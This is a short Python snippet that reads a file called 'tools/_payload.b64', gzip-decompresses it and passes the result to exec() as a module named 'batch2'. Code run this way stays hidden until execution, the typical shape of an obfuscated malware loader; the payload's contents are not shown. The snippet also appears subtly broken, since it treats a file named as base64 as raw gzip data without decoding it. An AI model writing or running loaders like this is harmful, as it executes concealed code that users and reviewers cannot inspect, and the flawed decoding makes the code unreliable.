import gzip, pathlib
raw = pathlib.Path('tools/_payload.b64').read_bytes()
code = gzip.decompress(raw)
exec(compile(code, 'batch2', 'exec'), {'__name__': '__main__'})
